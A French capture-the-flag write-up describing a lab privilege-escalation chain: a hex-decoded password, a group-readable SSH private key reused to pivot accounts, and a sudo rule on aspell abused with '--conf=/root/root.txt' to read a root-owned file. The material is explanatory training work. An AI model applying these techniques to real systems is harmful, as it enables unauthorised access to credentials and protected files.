> ![Yer a Wizard](/screenshots/yer_a_wizard_2/year_a_wizard_2.png)
# Challenge Yer a Wizard #2

**Difficulté :** Easy
**Objectif :** récupérer `root.txt`
**Catégorie :** Cracking
**Point de départ :** accès SSH en tant que `hagrid` (obtenu dans
[Yer a Wizard #1](/cracking/yer_a_wizard.md))

## Techniques utilisées

- Décodage de données encodées (hexadécimal)
- Connexion à distance authentifiée (SSH), multi-utilisateurs
- Exploitation de permissions faibles sur une clé privée SSH (accès
  via appartenance à un groupe)
- Élévation de privilèges via une règle `sudo` mal configurée   (détournement de `aspell` pour une lecture de fichier arbitraire)

## Outils utilisés

- ssh - connexion à distance authentifiée (mot de passe puis clé
  privée)
- chmod - modification de permissions de fichiers
- aspell (commande autorisée en sudo, détournée)

## Étapes réalisées

### 1. Résolution de l'énigme et pivot vers `dumbledore`

Dans le dossier de `hagrid`, le fichier `riddle.txt` n'était pas lisible. Nous avons modifié ses permissions :

```bash
chmod 644 /home/hagrid/riddle.txt
```

La lecture de l'énigme nous a fourni une chaîne encodée. Une fois décodée de l'hexadécimal, elle a révélé le mot de passe de `dumbledore` :

```text
ByMerlinBeard!
```

Nous nous sommes connectés en SSH avec ce compte :

```bash
ssh dumbledore@10.10.0.22
```

### 2. Exploitation du groupe `headmaster`

En vérifiant les groupes de `dumbledore`, nous avons vu qu'il appartenait au groupe `headmaster`.
Nous avons inspecté le dossier SSH de l'utilisateur `harry` :

```bash
ls -la /home/harry/.ssh
```

Le fichier `id_ed25519` (clé privée) était lisible par le groupe `headmaster`. Nous avons copié et reconstruit proprement cette clé dans `/tmp/harry.key`, puis sécurisé ses permissions :

```bash
chmod 600 /tmp/harry.key
```

Nous nous sommes connectés localement en tant que `harry` :

```bash
ssh -i /tmp/harry.key harry@127.0.0.1
```

### 3. Élévation de privilèges avec `aspell`

Nous avons vérifié les droits sudo de `harry` :

```bash
sudo -l
```

Résultat :

```text
(root) NOPASSWD: /usr/bin/aspell
```

Nous avons forcé `aspell` à lire le fichier cible en l'exécutant en
tant que root :

```bash
sudo /usr/bin/aspell --conf=/root/root.txt
```

Le programme a retourné une erreur contenant le contenu encodé du
fichier. Après décodage final, nous avons obtenu le flag root.

## Chaîne complète d'exploitation

```text
SSH hagrid (obtention de user.txt)
 ↓
chmod riddle.txt + décodage hexadécimal
 ↓
mot de passe : ByMerlinBeard!
 ↓
SSH dumbledore
 ↓
accès via groupe headmaster (id_ed25519 de harry)
 ↓
SSH harry
 ↓
sudo -l (aspell)
 ↓
lecture indirecte de /root/root.txt via --conf
 ↓
flag root
```


```text
{EPI-masked-flag}
```


## Conclusion

L'accès `root` a été obtenu par un enchaînement de trois faiblesses exploitées : 
- un mot de passe caché dans un fichier encodé en hexadécimal (`riddle.txt`) a permis d'aller vers `dumbledore` ; 
- l'appartenance de ce compte au groupe `headmaster` a donné accès en lecture à la clé privée SSH de `harry`; 
- une règle `sudo` autorisant l'exécution de `aspell` sans mot de passe a permis de détourner l'option `--conf` de cet outil pour lire le contenu de `/root/root.txt`, (rien dans cette commande n'est censé donner accès à des fichiers arbitraires). 
Cette chaîne illustre comment des négligences (mot de passe mal caché, permissions de groupe trop larges, binaire autorisé sans restriction de paramètres) donnent des failles jusqu'à `root`.